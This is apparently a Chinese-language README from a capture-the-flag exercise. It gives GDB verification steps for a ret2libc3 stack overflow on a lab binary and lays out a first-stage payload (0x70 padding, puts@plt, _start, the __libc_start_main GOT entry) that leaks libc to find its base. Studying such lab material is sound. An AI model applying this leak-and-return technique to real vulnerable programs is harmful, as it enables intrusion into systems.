# ret2libc3 GDB 验证脚本

在 `cases/ret2libc3` 目录下运行，并先按 `analysis.md` 获取
`target/ret2libc3`、激活项目虚拟环境。

## 1. 生成输入

```bash
python debug/make_inputs.py
```

生成 `/tmp/ret2libc3_in.txt` 和 `/tmp/ret2libc3_payload1.bin`
（`0x70` 填充 + `puts@plt` + `_start` + `GOT['__libc_start_main']`）。

## 2. 查看偏移

```bash
gdb -q ./target/ret2libc3 -batch -x debug/check_stack.gdb
```

应输出 `ebp - s = 0x6c`。

## 3. 查看泄漏点

```bash
gdb -q ./target/ret2libc3 -batch -x debug/check_leak.gdb
```

在 `main` 的 `ret` 与 `puts@plt` 处断下，应看到：

```text
first stack word = 0x8048460
at puts@plt: [esp]=0x80484d0 [esp+4]=0x804a024
GOT[__libc_start_main] = 0x........
```

`info proc mappings` 中第一条 `libc.so.6` 映射的起始地址就是 libc 基址；
`GOT - base` 应等于实际 libc 中 `__libc_start_main` 的偏移
（本环境为 `0x21560`）。

## 4. 查看第二次 main 的偏移

```bash
gdb -q ./target/ret2libc3 -batch -x debug/check_second.gdb
```

跳过第一次 `gets`，在 `_start` 重新进入 `main` 后的第二次 `gets` 处断下；
应再次得到 `ebp - s = 0x6c`，返回地址偏移仍为 `0x70`，与第二阶段的
payload 一致。
